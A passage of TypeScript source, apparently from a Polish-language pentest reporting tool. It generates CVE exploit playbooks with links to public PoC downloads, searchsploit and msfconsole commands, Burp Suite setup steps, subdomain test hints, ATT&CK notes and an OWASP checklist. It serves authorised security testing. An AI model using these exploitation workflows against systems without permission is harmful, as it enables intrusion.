    };
    for (const l of verLinks) addLink(l);
    for (const id of ids) for (const l of f.exploitPoCs?.[id] || []) addLink(l, `${esc(id)}: `, id);
    const cveParts = ids.slice(0, 6).map(id => {
      const m = metaOf(id);
      const bits = [id, m?.kev ? "🔥KEV" : "", m?.cvss !== undefined ? `CVSS ${m.cvss}` : "", m?.epss !== undefined ? `EPSS ${(m.epss * 100).toFixed(1)}%` : ""].filter(Boolean);
      const poc = (f.exploitPoCs?.[id] || []).length;
      return `<b>${esc(bits.join(" "))}</b>${poc ? ` (${poc} PoC)` : ""} · ${linkHtml(`https://nvd.nist.gov/vuln/detail/${encodeURIComponent(id)}`, "NVD")}`;
    });
    const search = exploitSearchLinksFor(t.name, t.version).slice(0, 6).map(l => linkHtml(l.url, l.source)).join(" · ");
    const cveSearch = !ids.length ? "" : ` · CVE: ${ids.slice(0, 3).map(id => linkHtml(`https://www.exploit-db.com/search?cve=${encodeURIComponent(id)}`, `EDB ${id}`)).join(" · ")}`;
    const status = eol && !eol.supported ? ` — 🔴 EOL${eol.eol ? ` od ${eol.eol}` : ""}` : eol ? " — ✅ wspierany" : "";
    const header = `<b>${esc(t.name)} ${esc(t.version)}</b>${status}${ids.length ? ` · CVE (${ids.length}): ${cveParts.join(" · ")}` : " · brak dopasowanych CVE w tej sesji"}`;
    const dl = downloads.length
      ? `✅ <b>Pobierz / otwórz zweryfikowany link do exploita/PoC:</b> ${downloads.join(" · ")}`
      : "⚠️ brak zweryfikowanego bezpośredniego PoC dla tej wersji w tej sesji — użyj wyszukiwarek poniżej i zweryfikuj payload ręcznie";
    const offline = `⌨️ <b>Offline:</b> <code>searchsploit ${esc(t.name)} ${esc(t.version)}</code>${ids.length ? ` · <code>searchsploit ${esc(ids[0])}</code>` : ""} · <code>msfconsole -q -x "search ${esc(t.name.toLowerCase().split(/[^a-z0-9]+/)[0] || t.name)}"</code>`;
    return `${header}<br>&nbsp;&nbsp;${dl}<br>&nbsp;&nbsp;🔎 <b>Szukaj payloadów:</b> ${search}${cveSearch}<br>&nbsp;&nbsp;${offline}`;
  });
  return lines.join("<br>");
}
/** Playbook per CVE: wykryta aplikacja/wersja → bezpośrednie pobrania exploita → wyszukiwarki → krok po kroku w Burpie → dowód. */
function cveExploitPlaybookHtml(f: Facts): string {
  const metas = f.cveDetails || [];
  const osvByCve = new Map<string, NonNullable<Facts["osvFindings"]>>();
  for (const o of f.osvFindings || []) {
    for (const c of o.cves || []) {
      const k = c.toUpperCase();
      osvByCve.set(k, [...(osvByCve.get(k) || []), o]);
    }
  }
  const ids = uniq([
    ...metas.map(m => m.id.toUpperCase()),
    ...(f.kevCves || []).map(x => x.toUpperCase()),
    ...Array.from(osvByCve.keys()),
  ]).slice(0, 8);
  if (!ids.length) return "";
  const host = f.hostname || f.ip || "<cel>";
  const apps: Array<{ name: string; version: string }> = [];
  const seenApps = new Set<string>();
  const pushApp = (name: string, version: string) => {
    if (!name || !version) return;
    const k = `${name} ${version}`.toLowerCase();
    if (seenApps.has(k)) return;
    seenApps.add(k);
    apps.push({ name, version });
  };
  for (const t of f.technologies || []) if (t.name && t.version) pushApp(t.name, t.version);
  for (const cpe of f.cpes || []) { const p = parseCpe(cpe); if (p?.version) pushApp(p.product.replace(/_/g, " "), p.version); }
  const blocks: string[] = [];
  for (const id of ids) {
    const meta = metas.find(m => m.id.toUpperCase() === id);
    const osv = osvByCve.get(id) || [];
    const matched: string[] = [];
    for (const t of apps) {
      const tech = { name: t.name, version: t.version, source: "fingerprint" } as Tech;
      if (techCveIds(f, tech).includes(id)) matched.push(`${t.name} ${t.version}`);
    }
    for (const o of osv) matched.push(`${o.name} ${o.version} (${o.ecosystem}:${o.pkg})`);
    for (const [cpe, list] of Object.entries(f.productCves || {})) {
      if (!list.map(x => x.toUpperCase()).includes(id)) continue;
      const p = parseCpe(cpe);
      if (p) matched.push(`${p.product.replace(/_/g, " ")} ${p.version} (CIRCL — dopasowanie produktu, bez potwierdzenia wersji)`);
    }
    const uniqMatched = uniq(matched);
    const downloads: string[] = [];
    const seenUrl = new Set<string>();
    const addDl = (l: ExploitLink, prefix = "") => {
      if (downloads.length >= 6 || seenUrl.has(l.url)) return;
      seenUrl.add(l.url);
      downloads.push(`${prefix}${linkHtml(exploitDownloadHref(l.url), `⤓ ${l.label}`)} <span class="muted">(${esc(l.source)}${l.versionMatch ? " · 🎯 wersja" : ""})</span>${msfUseHint(l.url, host)}`);
    };
    for (const l of f.exploitPoCs?.[id] || []) addDl(l);
    for (const t of apps) if (matched.includes(`${t.name} ${t.version}`)) {
      const key = `${t.name} ${t.version}`.toLowerCase();
      for (const l of f.versionExploits?.[key] || []) addDl(l);
    }
    const fixed = uniq(osv.flatMap(o => o.fixed || []));
    const osvRefs: Array<{ type?: string; url: string }> = [];
    const seenRef = new Set<string>();
    for (const o of osv) for (const r of o.refs || []) if (!seenRef.has(r.url)) { seenRef.add(r.url); osvRefs.push(r); }
    const badges = [
      meta?.kev ? `🔥 KEV${meta.kevDue ? ` (łatka do ${meta.kevDue.slice(0, 10)})` : ""}` : "",
      meta?.kevRansomware ? `ransomware: ${meta.kevRansomware}` : "",
      meta?.cvss !== undefined ? `CVSS ${meta.cvss}${meta.severity ? ` ${meta.severity}` : ""}` : "",
      meta?.epss !== undefined ? `EPSS ${(meta.epss * 100).toFixed(2)}%` : "",
      meta?.cwe ? `${meta.cwe}` : "",
      meta?.published ? `publikacja ${meta.published.slice(0, 10)}` : "",
    ].filter(Boolean);
    let block = `<b>${esc(id)}</b>${badges.length ? ` — ${esc(badges.join(" · "))}` : ""}`;
    if (meta?.title) block += `<br>&nbsp;&nbsp;📝 <b>Opis:</b> ${esc(meta.title)}`;
    else if (osv.length) block += `<br>&nbsp;&nbsp;📝 <b>Opis:</b> ${esc(osv[0].summary || osv[0].id)}`;
    const longDesc = (meta?.description || "").replace(/\s+/g, " ").trim();
    if (longDesc && longDesc.length > (meta?.title || "").length + 40) block += `<br>&nbsp;&nbsp;📖 <b>Szczegóły:</b> ${esc(longDesc.slice(0, 420))}${longDesc.length > 420 ? " …" : ""}`;
    if (uniqMatched.length) block += `<br>&nbsp;&nbsp;🎯 <b>Dotyczy wykrytej aplikacji/wersji:</b> ${esc(uniqMatched.slice(0, 6).join(" · "))}`;
    else block += `<br>&nbsp;&nbsp;🎯 <b>Dopasowanie do wersji:</b> brak bezpośredniego powiązania z wykrytym komponentem w tej sesji — porównaj opis CVE i CPE z wersją potwierdzoną na żywo.`;
    if (fixed.length) block += `<br>&nbsp;&nbsp;🩹 <b>Wersje z poprawką (OSV.dev):</b> ${esc(fixed.join(", "))} — jeśli wykryta wersja jest niższa, aktualizacja zamyka temat.`;
    if (meta?.affected?.length) block += `<br>&nbsp;&nbsp;📐 <b>Podatne zakresy (NVD/CPE):</b> ${esc(meta.affected.slice(0, 2).join(" | ").slice(0, 260))}`;
    if (downloads.length) block += `<br>&nbsp;&nbsp;✅ <b>Pobierz / otwórz zweryfikowany exploit/PoC:</b> ${downloads.join(" · ")}`;
    else block += `<br>&nbsp;&nbsp;⚠️ <b>Brak zweryfikowanego bezpośredniego linku do PoC w tej sesji</b> — skorzystaj z wyszukiwarek poniżej; wyniki wyszukiwania to nie potwierdzony exploit, zweryfikuj kod i wersję.`;
    block += `<br>&nbsp;&nbsp;🔎 <b>Wyszukiwarki payloadów:</b> ${cveSearchLinksHtml(id)}`;
    const firstDl = (f.exploitPoCs?.[id] || [])[0];
    const burpTip = firstDl
      ? burpTipFor(firstDl, `${meta?.title || ""} ${(meta?.description || "").slice(0, 300)}`)
      : "Repeater: najpierw potwierdź wersję (nagłówek/plik), potem odtwórz żądanie z PoC 1:1; parametr z payloadem testuj w Intruderze tylko z małą, kontrolowaną listą; ruch msfconsole przepuszczaj przez proxy Burpa.";
    block += `<br>&nbsp;&nbsp;🧰 <b>Burp:</b> ${esc(burpTip)}`;
    block += `<br>&nbsp;&nbsp;📋 <b>Krok po kroku:</b> 1) Potwierdź wersję aplikacji (nmap -sV/whatweb/plik readme) — banner to hipoteza. 2) Otwórz bezpośredni link PoC powyżej i przeczytaj warunki wstępne (uwierzytelnienie, konfiguracja, wpływ na cel). 3) Najpierw test nieinwazyjny: <code>nmap --script vuln</code>/check modułu MSF/nuclei (jeśli szablon istnieje) lub żądanie w Repeaterze zgodne z PoC. 4) Pełny exploit uruchom najpierw na kopii/labie; na produkcji tylko w granicach RoE. 5) Zapisz dowód: żądanie + odpowiedź + czas + konto testowe + komendę terminala.`;
    if (osv.length) {
      const idsTxt = uniq(osv.map(o => `${o.id} (${o.ecosystem}:${o.pkg})`)).slice(0, 4).join(" · ");
      block += `<br>&nbsp;&nbsp;📦 <b>OSV.dev:</b> ${esc(idsTxt)}${osvRefs.length ? ` · referencje: ${osvRefs.slice(0, 4).map(r => linkHtml(r.url, r.type || "advisory/patch")).join(" · ")}` : ""}`;
    }
    blocks.push(block);
  }
  const intro = `Dla każdego CVE (max 8) poniżej: opis, dopasowanie do wykrytej aplikacji/wersji, bezpośrednie pobrania zweryfikowanych PoC/exploitów (Exploit-DB, GitHub PoC, moduły MSF, Rapid7), wyszukiwarki payloadów, użycie w Burpie i konkretna kolejność testu. Linki ⤓ prowadzą do pobrania payloadu; 🔎 to wyszukiwarki (nie potwierdzony exploit). Najpierw potwierdź wersję, potem testuj nieinwazyjnie, pełny PoC tylko w RoE/labie.`;
  return `${esc(intro)}<br><br>${blocks.join("<br><br>")}`;
}
/** Zwięzła lista podatności pakietów open-source z OSV.dev (CVE/GHSA, wersja, poprawka, referencje). */
function osvFindingsHtml(f: Facts): string {
  const findings = (f.osvFindings || []).slice(0, 24);
  if (!findings.length) {
    if (!(f.osvChecked || 0)) return "";
    return `Sprawdzono ${f.osvChecked} pakietów open-source w OSV.dev — brak znanych podatności dla tych wersji (to nie dowód braku podatności; potwierdź wersję i sprawdź NVD/CIRCL).`;
  }
  const lines = findings.map(o => {
    const refs = (o.refs || []).slice(0, 3).map(r => linkHtml(r.url, r.type || "źródło")).join(" · ");
    return `<b>${esc(o.id)}</b>${o.aliases.length ? ` (${esc(o.aliases.slice(0, 5).join(", "))})` : ""} — <b>${esc(o.name)} ${esc(o.version)}</b> <span class="muted">(${esc(o.ecosystem)}:${esc(o.pkg)})</span>${o.severity ? ` · ${esc(o.severity)}` : ""}${o.fixed?.length ? ` · poprawka: ${esc(o.fixed.join(", "))}` : ""}<br>&nbsp;&nbsp;${esc((o.summary || "brak opisu").slice(0, 220))}${refs ? `<br>&nbsp;&nbsp;🔗 ${refs}` : ""}`;
  });
  return `<i>OSV.dev: sprawdzono ${f.osvChecked || 0} pakietów, znaleziono ${f.osvFindings?.length || 0} podatności. Mapowanie technologia→pakiet jest heurystyczne — potwierdź wersję i przeczytaj zakres podatności.</i><br>${lines.join("<br>")}`;
}
/** Praktyczny przewodnik konfiguracji Burp Suite pod ten cel: project/scope/proxy/sesja/Intruder/Collaborator/Logger++/BApps. */
function burpSetupGuide(f: Facts): string {
  const host = f.hostname || f.ip || "<cel>";
  const base = f.baseDomain || f.hostname || host;
  const stack = `${(f.technologies || []).map(t => `${t.name} ${t.version || ""}`).join(" ")} ${f.serverHeader || ""} ${f.poweredBy || ""}`.toLowerCase();
  const bapps: string[] = ["Autorize — automatyczne porównanie autoryzacji sesji A/B", "Param Miner — ukryte parametry i nagłówki", "Collaborator Everywhere — wykrywanie blind SSRF/XXE/RCE", "Turbo Intruder — precyzyjne, kontrolowane serie żądań"];
  if (/jwt|oauth|openid|saml|sso/.test(stack) || (f.cookieIssues || []).some(c => /jwt/i.test(c))) bapps.push("JWT Editor + SAML Raider — test tokenów i asercji");
  if (/wordpress|woocommerce/.test(stack) || f.wpChecks?.length) bapps.push("WPScan — wersje wtyczek/motywów i użytkownicy");
  if (/graphql/.test(stack) || (f.pageInfo?.endpoints || []).some(e => /graphql/i.test(e))) bapps.push("InQL — introspekcja i testy GraphQL");
  if (/java|spring|tomcat|struts|log4j/.test(stack)) bapps.push("Java Deserialization Scanner + Hackvertor — payloady i kodowanie");
  if (/php|laravel|symfony/.test(stack)) bapps.push("Backslash Powered Scanner — fuzzing składniowy");
  if ((f.pageInfo?.sourceMaps || []).length || /react|angular|vue|svelte/.test(stack)) bapps.push("DOM Invader (wbudowany) — DOM XSS i źródła/ujścia");
  const lines = [
    `1. Projekt: Burp → New project → Temporary/disk project o nazwie „${host}”. Trzymaj osobny projekt na cel, aby historia i dowody nie mieszały się z innymi zleceniami.`,
    `2. Zakres (Target → Scope): dodaj ${host} oraz *.${base} (jeśli zakres obejmuje subdomeny); włącz „Use suite scope” w Proxy i Repeaterze. Do scope dodaj też porty ze skanu: ${(f.openPorts || []).slice(0, 20).join(", ") || "80, 443"}.`,
    `3. Proxy: Proxy → Proxy settings → listener 127.0.0.1:8080; przeglądarka przez proxy + zainstaluj certyfikat Burpa (http://burp). Włącz Intercept tylko na czas logowania/formularzy; na co dzień pracuj na HTTP history.`,
    `4. Mapowanie celu: przejdź stronę ręcznie (HTTP i HTTPS, także przekierowania), uruchom ewentualny crawler w scope, a następnie w Site map oznacz kolorem: czerwony = CVE/KEV/panel, żółty = hipoteza (CORS, cookies, endpointy), zielony = odczyt baseline.`,
    `5. Sesja i role: utwórz dwa konta testowe (A i B) zgodnie z RoE. Proxy → Sessions → Session handling rules → makro logowania (np. POST na formularz logowania) + „Update cookie/token”; dla tokenów JWT użyj BApp JWT Editor. Bez drugiego konta testuj tylko wymuszenie uwierzytelnienia (usunięcie tokenu/cookie).`,
    `6. Repeater: dla każdego ustalenia z tego skanu wyślij żądanie 1:1 (payload z PoC tylko w miejsce wskazane w PoC). Zapisuj żądanie i odpowiedź (Save items), dodawaj czas wykonania i komentarz. Intruder/Turbo Intruder uruchamiaj dopiero po potwierdzeniu parametru w Repeaterze i tylko z małą listą.`,
    `7. Collaborator: dla parametrów URL/host/plik/webhook w endpointach (${(f.pageInfo?.endpoints || []).length} z JS) podstaw adres Collaboratora i obserwuj DNS/HTTP. Collaborator Everywhere automatycznie wstrzykuje payloady OOB w nagłówki — włącz tylko w granicach RoE.`,
    `8. Cookies/Sequencer: dla cookies sesyjnych sprawdź flagi Secure/HttpOnly/SameSite/Domain i rotację po logowaniu; Sequencer służy do oceny losowości tokenu sesyjnego (próbka w RoE, bez obciążania produkcji).`,
    `9. Logger++: włącz logowanie żądań i odpowiedzi z filtrami po statusie 401/403/500, rozmiarze odpowiedzi i parametrach; eksportuj trafienia jako dowód. Nie loguj pełnych sekretów — redaguj wartości w raporcie.`,
    `10. BApps (Extensions → BApp Store): ${uniq(bapps).join("; ")}. Po instalacji skonfiguruj Autorize (nagłówek/cookie sesji B) i dodaj scope.`,
    `11. Dowody: każde ustalenie = żądanie + odpowiedź + komentarz (data, godzina, konto testowe) + komenda z terminala, jeśli była użyta. Na końcu: Burp → Save items / eksport do raportu.`,
  ];
  if (f.cves?.length || f.cveDetails?.length) lines.push(`12. CVE (${f.cves?.length || f.cveDetails?.length}) i wersje: najpierw potwierdź wersję w HTTP history/Repeaterze, potem odtwórz payload z bezpośredniego PoC (sekcja exploit matrix). Ruch modułu msfconsole przepuść przez proxy Burpa — HTTP history będzie dowodem.`);
  return lines.join("\n");
}
/** Klasyfikacja subdomeny po wzorcu nazwy: kategoria, priorytet testu i konkretna czynność weryfikacyjna. */
const SUBDOMAIN_PATTERNS: Array<{ re: RegExp; category: string; priority: number; test: string }> = [
  { re: /^(admin|administrator|panel|cpanel|plesk|webmin|phpmyadmin|adminer|manage|manager|console|dashboard)/i, category: "Panele administracyjne", priority: 1, test: "Sprawdź stronę logowania, MFA, allowlistę IP, domyślne konta (tylko testowe) i wersję panelu; Burp Intercept logowania + Repeater." },
  { re: /^(jenkins|gitlab|github|bitbucket|jira|confluence|sonar|nexus|harbor|registry|drone|teamcity|bamboo|argo|rancher|portainer|kibana|grafana|prometheus|alertmanager)/i, category: "DevOps / CI/CD / monitoring", priority: 1, test: "Sprawdź anonimowy dostęp, rejestrację, wersję i CVE; Jenkins: /script, /cli; GitLab: /users/sign_up, /api/v4; Grafana/Kibana: domyślne dane i wersja." },
  { re: /^(dev|develop|development|staging|stage|test|testing|qa|uat|preprod|pre|sandbox|demo|beta|alpha|old|legacy|backup)/i, category: "Środowiska nieprodukcyjne", priority: 2, test: "Sprawdź, czy środowisko jest publiczne, czy ma inne dane/logowanie niż produkcja, czy nie ujawnia stack trace/debugowania i czy nie jest porzucone (dangling CNAME)." },
  { re: /^(api|api-|apiv|rest|graphql|gateway|ws|websocket|socket|grpc|swagger|openapi|docs|developer|developers)/i, category: "API / dokumentacja", priority: 2, test: "Pobierz /swagger, /openapi.json, /api-docs, /graphql; sprawdź autoryzację per endpoint, IDOR/BOLA, rate limiting i wersjonowanie; Burp Autorize." },
  { re: /^(vpn|remote|rdp|ssh|citrix|remoteaccess|ztna|globalprotect|anyconnect|fortinet|pulse|sso|auth|login|idp|adfs|okta|keycloak)/i, category: "Dostęp zdalny / tożsamość", priority: 1, test: "Zidentyfikuj produkt i wersję (nmap -sV, certyfikat TLS, nagłówki), sprawdź MFA, aktualność i znane CVE; bez brute-force i bez testów DoS." },
  { re: /^(mail|webmail|smtp|imap|pop|autodiscover|autoconfig|mx|owa|exchange|roundcube|zimbra|postfix|mailgun)/i, category: "Poczta", priority: 2, test: "Sprawdź SPF/DKIM/DMARC dla subdomeny, wersję webmaila/Exchange, przekierowania i otwarty relay (tylko odczyt w RoE)." },
  { re: /^(git|svn|hg|repo|repository|code|source|build|artifactory|maven|npm|pypi)/i, category: "Repozytoria / artefakty", priority: 2, test: "Sprawdź, czy repozytorium/artefakty są publiczne (odczyt tylko w RoE), czy nie ma sekretów w historii i czy nie da się anonimowo wgrać ani wypchnąć kodu (push)." },
  { re: /^(cdn|static|assets|img|images|media|files|download|uploads|storage|s3|blob)/i, category: "Zasoby / storage", priority: 3, test: "Sprawdź listing katalogów, otwarte buckety/kontery (anonimowy odczyt tylko w RoE), nagłówki cache i ewentualne source mapy." },
  { re: /^(db|database|mysql|postgres|postgresql|mongo|mongodb|redis|elastic|elasticsearch|kafka|rabbitmq|mssql|oracle|phpmyadmin)/i, category: "Bazy danych / middleware", priority: 1, test: "Potwierdź port i wersję (nmap -sV), sprawdź czy wymaga uwierzytelnienia; przy braku uwierzytelnienia nie pobieraj danych — zgłoś ryzyko i udokumentuj je bannerem usługi." },
  { re: /^(internal|intranet|corp|office|extranet|partner|partners|b2b|supplier|hr|erp|crm|sap|sharepoint|owa)/i, category: "Aplikacje biznesowe / wewnętrzne", priority: 2, test: "Sprawdź, czy aplikacja wewnętrzna jest przypadkiem publiczna; zidentyfikuj produkt/wersję, metodę logowania i SSO; przetestuj autoryzację ról kontami testowymi." },
  { re: /^(portal|app|my|secure|account|accounts|auth|login|signin|sso|oauth|id|profile|user|members)/i, category: "Portal użytkownika / logowanie", priority: 2, test: "Przejrzyj przepływy rejestracji, resetu hasła, MFA i SSO; sprawdź cookies sesyjne, rotację tokenów, enumerację kont i nagłówki cache stron logowania." },
  { re: /^(www|web|site|shop|store|blog|news|m|mobile|support|help|status|docs|wiki|forum)/i, category: "Serwisy publiczne", priority: 3, test: "Zidentyfikuj CMS/framework i wersję, sprawdź nagłówki, formularze, robots.txt/sitemap, panel /admin oraz aktualność wtyczek." },
  { re: /^(camera|cctv|iot|router|switch|nas|printer|temperature|sensor|scada|plc|hmi|vpn2|voip|pbx)/i, category: "IoT / urządzenia / OT", priority: 1, test: "Zidentyfikuj producenta i model (banner, certyfikat, HTTP title), sprawdź domyślne dane logowania tylko na urządzeniu testowym/za zgodą, aktualność firmware i ekspozycję paneli." },
];
function subdomainPatternFor(name: string): { category: string; priority: number; test: string } {
  const label = name.split(".")[0].toLowerCase();
  return SUBDOMAIN_PATTERNS.find(p => p.re.test(label)) || { category: "Inne / nieklasyfikowane", priority: 4, test: "Sprawdź ręcznie: banner HTTP, certyfikat TLS (SAN), nagłówki, tytuł strony i skojarzone porty; potwierdź, czy host należy do celu i czy nie jest porzucony." };
}
/** Mapowanie technik ATT&CK (np. T1190) na czytelny opis i praktyczną czynność weryfikacyjną. */
const ATTACK_ID_INFO: Record<string, { name: string; note: string }> = {
  T1595: { name: "Active Scanning", note: "skanowanie aktywne tylko w RoE; potwierdź wersje nmap -sV/nuclei" },
  "T1595.002": { name: "Vulnerability Scanning", note: "nuclei/msf check po potwierdzeniu wersji, bez skanów destrukcyjnych" },
  T1592: { name: "Gather Victim Host Information", note: "fingerprint nagłówków, certyfikatów i technologii" },
  T1590: { name: "Gather Victim Network Information", note: "DNS/BGP/CT — mapa infrastruktury" },
  T1596: { name: "Search Open Technical Databases", note: "Shodan, CT, OTX, NVD — dane pasywne" },
  T1589: { name: "Gather Victim Identity Information", note: "e-maile w HTML, WHOIS, security.txt" },
  T1190: { name: "Exploit Public-Facing Application", note: "CVE z PoC/KEV: najpierw sprawdź w labie, a potem wyślij pojedyncze żądanie 1:1 z payloadem z PoC w Repeaterze" },
  T1133: { name: "External Remote Services", note: "VPN/RDP/SSH/panel — sprawdź MFA, allowlistę i wersję" },
  T1078: { name: "Valid Accounts", note: "konta testowe, MFA, enumeracja kont, domyślne hasła tylko w RoE" },
  T1110: { name: "Brute Force", note: "kontrolowana mała seria prób (rate limit/lockout), bez słowników" },
  T1552: { name: "Unsecured Credentials", note: "sekrety w HTML/JS/source mapach — gitleaks, rotacja" },
  "T1552.001": { name: "Credentials In Files", note: "sekrety w plikach i source mapach — przeszukaj JS/HTML" },
  T1539: { name: "Steal Web Session Cookie", note: "CORS + flagi cookies + rotacja sesji" },
  "T1550.001": { name: "Application Access Token", note: "JWT/OAuth/SAML — alg=none, key confusion, scope, rotacja" },
  T1059: { name: "Command and Scripting Interpreter", note: "RCE/command injection — kontrolowany marker, pełne PoC tylko na kopii" },
  T1505: { name: "Server Software Component", note: "wtyczki/komponenty serwera — wersje i CVE" },
  "T1505.003": { name: "Web Shell", note: "unrestricted upload — kontrolny plik tylko w RoE, usuń po teście" },
  T1566: { name: "Phishing", note: "SPF/DKIM/DMARC — oceń ryzyko spoofingu, nie wysyłaj wiadomości" },
  T1584: { name: "Compromise Infrastructure", note: "takeover lub dangling CNAME/NS: zweryfikuj, czy wskazany zasób nadal należy do organizacji, zanim uznasz go za przejęty" },
  "T1584.001": { name: "Domains", note: "dangling CNAME/delegacje NS — sprawdź, czy nazwa jest zwolniona" },
  T1557: { name: "Adversary-in-the-Middle", note: "TLS/HSTS/mixed content — testssl.sh, sslscan" },
  T1046: { name: "Network Service Discovery", note: "potwierdź porty nmap -sV, najpierw banner" },
  T1087: { name: "Account Discovery", note: "enumeracja użytkowników (np. WordPress /wp-json/wp/v2/users, ?author=1)" },
  T1213: { name: "Data from Information Repositories", note: "publiczne bazy/API — test tylko odczytem, bez eksportu danych" },
  T1071: { name: "Application Layer Protocol", note: "kontekst C2 z OTX — skoreluj IOC z logami DNS/proxy/EDR" },
  T1598: { name: "Phishing for Information", note: "formularze/klienci poczty — nie wysyłaj phishingu poza RoE" },
  T1608: { name: "Stage Capabilities", note: "hosting/zależności CDN — sprawdź SRI i integralność zasobów" },
};
function attackIdLabel(id: string): string {
  const key = id.toUpperCase();
  const info = ATTACK_ID_INFO[key] || ATTACK_ID_INFO[key.split(".")[0]];
  return info ? `${key} ${info.name} — ${info.note}` : `${key} (brak opisu w słowniku skanera — sprawdź na attack.mitre.org)`;
}
function attackGlossaryLines(ids: string[]): string[] {
  return uniq(ids.map(id => id.toUpperCase())).slice(0, 30).map(id => `• ${attackIdLabel(id)}`);
}
/** Mapowanie wykrytych sygnałów na OWASP Top 10 (2021) z techniką testu w Burp i dowodem dla każdej kategorii. */
function owaspTop10Checklist(f: Facts): string[] {
  const stack = `${(f.technologies || []).map(t => `${t.name} ${t.version || ""}`).join(" ")} ${f.serverHeader || ""} ${f.poweredBy || ""} ${f.httpTitle || ""}`.toLowerCase();
  const endpoints = f.pageInfo?.endpoints?.length || 0;
  const admin = f.openAdminPanels?.length || 0;
  const riskyMethods = (f.httpMethods || []).filter(m => ["PUT", "DELETE", "PATCH", "TRACE"].includes(m));
  const sessionCookies = (f.cookieIssues || []).filter(issue => /sesyj|session|auth|token|sid|jwt|remember/i.test(issue));
  const riskyForm = (f.formFindings || []).length;
  const eolN = (f.eolStatus || []).filter(e => !e.supported).length;
  const wpStale = (f.wpChecks || []).filter(c => c.outdated).length;
  const cveN = f.cveDetails?.length || f.cves?.length || 0;
  const lines: string[] = [];
  const entry = (code: string, name: string, signals: string[], test: string, evidence: string) => {
    lines.push(`• ${code} ${name} — ${signals.length ? `sygnały w tym celu: ${signals.join("; ")}` : "brak bezpośrednich sygnałów w danych pasywnych (uwzględnij w teście manualnym)"}.\n   Test (Burp/narzędzia): ${test}\n   Dowód: ${evidence}`);
  };
  entry("A01:2021", "Broken Access Control", [
    ...(endpoints ? [`${endpoints} endpointów/API z JS`] : []),
    ...(admin ? [`${admin} publicznych paneli admin`] : []),
    ...(riskyMethods.length ? [`ryzykowne metody HTTP: ${riskyMethods.join(", ")}`] : []),
    ...(cveN ? [`CVE (${cveN}) — sprawdź klasy IDOR/authz w dopasowaniach`] : []),
  ], "BApp Autorize (sesja A z tokenem B na każdym endpoincie), Repeater z podmienionym ID/rolą, Intruder tylko na parametrach identyfikujących obiekt; sprawdź wymuszenie ścieżki /admin, /api/v1/users/{id}.", "odpowiedź z danymi obiektu B dla sesji A albo dostęp do funkcji admin bez uprawnień.");
  entry("A02:2021", "Cryptographic Failures", [
    ...(f.mixedContent?.length ? [`mixed content (${f.mixedContent.length})`] : []),
    ...(f.certExpired ? [`wygasłe certyfikaty CT: ${f.certExpired}`] : []),
    ...(f.tlsLatest?.notAfter ? [`certyfikat TLS do ${f.tlsLatest.notAfter}`] : []),
    ...(f.securityHeadersMissing?.some(h => /strict-transport/i.test(h)) ? ["brak HSTS"] : []),
    ...(f.cookieIssues?.some(c => /secure/i.test(c)) ? ["cookie bez Secure"] : []),
  ], "testssl.sh <host>:443 (protokoły, szyfry, HSTS, ważność certyfikatu), openssl s_client -connect; w Burpie sprawdź Set-Cookie (Secure/HttpOnly/SameSite) i czy logowanie idzie wyłącznie po HTTPS.", "raport testssl (słaby protokół/szyfr, brak HSTS), cookie sesyjne bez Secure, certyfikat niezgodny z SAN.");
  entry("A03:2021", "Injection", [
    ...(riskyForm ? [`${riskyForm} ustaleń z formularzy`] : []),
    ...(f.pageInfo?.forms ? [`${f.pageInfo.forms} formularzy (${f.pageInfo.passwordForms || 0} z hasłem)`] : []),
    ...(f.pageInfo?.endpoints?.length ? [`${f.pageInfo.endpoints.length} endpointów/API`] : []),
    ...(cveN ? [`CVE (${cveN}) — klasy SQLi/XSS/command w opisach CVE`] : []),
  ], "Repeater 1:1 z payloadem z PoC (SQLi: boolean/time, XSS: kontekst odbicia, komendy: wynik/czas), BApp Backslash Powered Scanner, Collaborator Everywhere (blind/OOB), sqlmap/commix tylko w RoE i tylko na potwierdzonym parametrze.", "różnica treści/czasu odpowiedzi, błąd SQL, wykonany marker XSS albo callback Collaboratora.");
  entry("A04:2021", "Insecure Design", [
    ...(f.pageInfo?.metaRefresh ? ["meta refresh (open redirect?)"] : []),
    ...(f.httpRedirects?.length ? [`łańcuch przekierowań (${f.httpRedirects.length})`] : []),
    ...(f.formFindings?.some(x => /GET|CSRF|hasło w query/i.test(x)) ? ["formularz z hasłem/GET bez CSRF"] : []),
    ...(f.passwordFormCacheIssue ? ["strona logowania cache'owana"] : []),
  ], "przejrzyj przepływy: rejestracja, reset hasła, zaproszenia, checkout — Repeater: powtórzenie kroku, pominięcie etapu, zmiana kolejności, wielokrotne użycie tokenu/linku; sprawdź limity i lockout.", "wykonanie kroku poza kolejnością, ponowne użycie linku/tokenu, brak limitu prób.");
  entry("A05:2021", "Security Misconfiguration", [
    ...(f.securityScore !== undefined && f.securityScore < 75 ? [`nagłówki bezpieczeństwa ${f.securityScore}%`] : []),
    ...(f.corsIssues?.length ? [`CORS: ${f.corsIssues.length} problemów`] : []),
    ...(f.infoDisclosure?.length ? [`ujawnienia w nagłówkach: ${f.infoDisclosure.length}`] : []),
    ...(f.uncommonHeaders?.length ? [`nietypowe nagłówki: ${f.uncommonHeaders.length}`] : []),
    ...(admin ? [`${admin} paneli admin`] : []),
    ...(f.pageInfo?.sourceMaps?.length ? [`source maps: ${f.pageInfo.sourceMaps.length}`] : []),
    ...(f.riskyServices?.length ? [`ryzykowne usługi: ${f.riskyServices.slice(0, 4).join(", ")}`] : []),
  ],
  "Repeater z obcymi nagłówkami (Origin, Host, X-Forwarded-Host, X-Forwarded-For), OPTIONS/TRACE/PUT na spokojnym zasobie, sprawdź katalogi /.git/, /.env, /backup, /server-status, /.well-known/security.txt; BApp Param Miner (ukryte parametry/nagłówki).", "nagłówek ACAO z obcym Originem, ujawniony plik/nagłówek wersji, działająca metoda zapisu/TRACE.");
  entry("A06:2021", "Vulnerable and Outdated Components", [
    ...(cveN ? [`${cveN} CVE`] : []),
    ...(f.kevCves?.length ? [`KEV: ${f.kevCves.length}`] : []),
    ...(eolN ? [`EOL: ${eolN} wersji`] : []),
    ...(wpStale ? [`nieaktualne WP: ${wpStale}`] : []),
    ...((f.technologies || []).some(t => t.version) ? [`wersje: ${(f.technologies || []).filter(t => t.version).slice(0, 6).map(t => `${t.name} ${t.version}`).join(", ")}`] : []),
  ], "potwierdź wersję (nmap -sV/whatweb/nagłówek), sprawdź CVE i gotowe PoC w sekcji Podatności oraz szablon Nuclei (nuclei -u <URL> -id CVE-...), MSF check dla modułu z listy, WPScan dla WordPress.", "banner + plik/nagłówek potwierdzający wersję, wynik check/Nuclei/msf, dopasowany wpis CVE + link do PoC.");
